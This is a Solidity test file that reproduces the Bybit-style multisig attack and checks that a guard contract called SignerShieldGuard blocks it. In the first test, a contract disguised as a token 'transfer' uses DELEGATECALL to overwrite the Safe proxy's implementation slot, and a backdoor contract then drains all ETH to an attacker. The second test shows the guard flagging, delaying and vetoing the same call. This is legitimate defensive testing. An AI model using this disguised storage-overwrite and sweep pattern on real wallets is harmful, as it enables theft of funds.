// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {console} from "forge-std/console.sol";
import {Enum} from "@safe/common/Enum.sol";
import {SafeTestBase} from "./SafeTestBase.sol";
import {SignerShieldGuard} from "../src/SignerShieldGuard.sol";

/// @dev Bybit (Feb 2025) pattern. Signers saw a token "transfer". It was a DELEGATECALL into this
///      contract, which runs in the Safe's storage and overwrites slot 0 (the proxy's masterCopy).
contract FakeToken {
    function transfer(address backdoor, uint256) external {
        assembly {
            sstore(0, backdoor)
        }
    }
}

/// @dev Once it is the Safe's masterCopy, every call to the Safe runs this code instead.
contract Backdoor {
    function sweepETH(address payable to) external {
        to.transfer(address(this).balance);
    }
}

contract BybitReplayTest is SafeTestBase {
    FakeToken fakeToken = new FakeToken();
    Backdoor backdoor = new Backdoor();
    address payable attacker = payable(makeAddr("attacker"));
    bytes looksLikeTransfer;

    function setUp() public {
        _deploySafe();
        looksLikeTransfer = abi.encodeCall(FakeToken.transfer, (address(backdoor), 0));
    }

    function _masterCopy() internal view returns (address) {
        return address(uint160(uint256(vm.load(address(safe), 0))));
    }

    function test_A_UnprotectedSafeIsDrained() public {
        console.log("=== A: Safe WITHOUT SignerShield ===");
        console.log("Safe balance before (wei):", address(safe).balance);

        // 2 of 3 owners sign what their UI shows as `transfer(...)`.
        _exec(address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall);
        console.log("masterCopy replaced by backdoor:", _masterCopy() == address(backdoor));

        Backdoor(address(safe)).sweepETH(attacker);
        console.log("Safe balance after  (wei):", address(safe).balance);
        console.log("Attacker received   (wei):", attacker.balance);

        assertEq(_masterCopy(), address(backdoor));
        assertEq(address(safe).balance, 0);
        assertEq(attacker.balance, 10 ether);
    }

    function test_B_ProtectedSafeBlocksAndVetoes() public {
        SignerShieldGuard guard = new SignerShieldGuard(address(safe), 120);
        _exec(address(safe), 0, abi.encodeCall(safe.setGuard, (address(guard))), Enum.Operation.Call);
        console.log("=== B: Safe WITH SignerShield ===");
        console.log("Safe balance before (wei):", address(safe).balance);

        bool high = guard.isHighRisk(address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall);
        console.log("Flagged HIGH RISK (DELEGATECALL to unknown contract):", high);
        assertTrue(high);

        // 1) Signed and submitted immediately: blocked, it was never scheduled.
        bytes32 key = guard.txKey(address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall, safe.nonce());
        _execReverts(
            abi.encodeWithSelector(SignerShieldGuard.NotScheduled.selector, key),
            address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall
        );
        console.log("Immediate execution: BLOCKED (NotScheduled)");

        // 2) A tricked owner schedules it; during the delay one honest owner vetoes.
        uint256 n = safe.nonce();
        vm.prank(owners[0]);
        guard.schedule(address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall, n);
        vm.prank(owners[2]);
        guard.veto(key);
        vm.warp(block.timestamp + 121);
        _execReverts(
            abi.encodeWithSelector(SignerShieldGuard.TxVetoed.selector, key),
            address(fakeToken), 0, looksLikeTransfer, Enum.Operation.DelegateCall
        );
        console.log("After delay + veto: BLOCKED (TxVetoed)");

        console.log("masterCopy unchanged:", _masterCopy() != address(backdoor));
        console.log("Safe balance after  (wei):", address(safe).balance);
        assertTrue(_masterCopy() != address(backdoor));
        assertEq(address(safe).balance, 10 ether);
    }
}
